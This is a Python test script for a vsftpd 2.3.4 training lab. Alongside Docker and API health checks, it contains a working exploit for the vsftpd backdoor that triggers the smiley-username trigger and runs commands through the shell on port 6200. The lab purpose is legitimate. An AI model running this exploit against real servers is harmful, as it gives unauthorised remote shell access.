#!/usr/bin/env python3
"""
vsftpd 2.3.4 Lab Test Script
Tests the lab functionality and exploitation
"""

import socket
import time
import sys
import subprocess
import json

def test_backend_api(host="localhost", port=3001):
    """Test if the backend API is running"""
    print("[*] Testing backend API...")
    try:
        import requests
        response = requests.get(f"http://{host}:{port}/api/health")
        if response.status_code == 200:
            data = response.json()
            print(f"[+] Backend API is healthy: {data}")
            return True
    except Exception as e:
        print(f"[-] Backend API test failed: {e}")
        return False

def test_docker():
    """Test if Docker is available and running"""
    print("[*] Testing Docker...")
    try:
        result = subprocess.run(['docker', 'info'], capture_output=True, text=True)
        if result.returncode == 0:
            print("[+] Docker is running")
            return True
    except Exception as e:
        print(f"[-] Docker test failed: {e}")
        return False

def test_vsftpd_image():
    """Test if the vulnerable vsftpd image exists"""
    print("[*] Checking for vsftpd image...")
    try:
        result = subprocess.run(['docker', 'images', 'vsftpd-vulnerable:2.3.4'], 
                              capture_output=True, text=True)
        if 'vsftpd-vulnerable' in result.stdout:
            print("[+] vsftpd vulnerable image exists")
            return True
        else:
            print("[-] vsftpd image not found. Please build it first.")
            return False
    except Exception as e:
        print(f"[-] Image check failed: {e}")
        return False

def test_exploitation(target_ip, target_port=21):
    """Test the vsftpd backdoor exploitation"""
    print(f"\n[*] Testing exploitation on {target_ip}...")
    
    try:
        # Step 1: Connect to FTP
        print("[*] Connecting to FTP service...")
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((target_ip, target_port))
        
        # Receive banner
        banner = s.recv(1024).decode('utf-8', errors='ignore')
        print(f"[+] Banner received: {banner.strip()}")
        
        if '2.3.4' not in banner:
            print("[!] Warning: Version 2.3.4 not detected in banner")
        
        # Step 2: Trigger backdoor
        print("[*] Triggering backdoor with username 'test:)'...")
        s.send(b"USER test:)\r\n")
        time.sleep(0.5)
        response = s.recv(1024).decode('utf-8', errors='ignore')
        print(f"[+] Response: {response.strip()}")
        
        s.send(b"PASS anything\r\n")
        time.sleep(0.5)
        s.close()
        
        # Step 3: Wait for backdoor to open
        print("[*] Waiting for backdoor to open...")
        time.sleep(2)
        
        # Step 4: Connect to backdoor
        print("[*] Connecting to backdoor on port 6200...")
        backdoor = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        backdoor.settimeout(5)
        backdoor.connect((target_ip, 6200))
        
        # Test command execution
        print("[*] Testing command execution...")
        backdoor.send(b"id\n")
        time.sleep(0.5)
        result = backdoor.recv(1024).decode('utf-8', errors='ignore')
        
        if 'uid=' in result:
            print(f"[+] Command execution successful: {result.strip()}")
            print("[+] EXPLOITATION SUCCESSFUL!")
            backdoor.close()
            return True
        else:
            print("[-] Command execution failed")
            backdoor.close()
            return False
            
    except socket.timeout:
        print("[-] Connection timeout - target might not be vulnerable")
        return False
    except ConnectionRefusedError:
        print("[-] Connection refused - service not running or port blocked")
        return False
    except Exception as e:
        print(f"[-] Exploitation failed: {e}")
        return False

def main():
    print("="*50)
    print("vsftpd 2.3.4 Lab Test Suite")
    print("="*50)
    print()
    
    # Run tests
    tests_passed = 0
    total_tests = 3
    
    # Test 1: Docker
    if test_docker():
        tests_passed += 1
    
    # Test 2: Image
    if test_vsftpd_image():
        tests_passed += 1
    
    # Test 3: Backend API
    if test_backend_api():
        tests_passed += 1
    
    print()
    print("="*50)
    print(f"Test Results: {tests_passed}/{total_tests} passed")
    
    if tests_passed == total_tests:
        print("[+] All tests passed! Lab is ready to use.")
        print()
        print("Optional: Test exploitation on a running container")
        print("1. Start a container through the web interface")
        print("2. Run: python test-lab.py <target-ip>")
    else:
        print("[-] Some tests failed. Please fix the issues above.")
    
    # If an IP is provided, test exploitation
    if len(sys.argv) > 1:
        target = sys.argv[1]
        print()
        print("="*50)
        print("Testing Exploitation")
        print("="*50)
        test_exploitation(target)

if __name__ == "__main__":
    main()
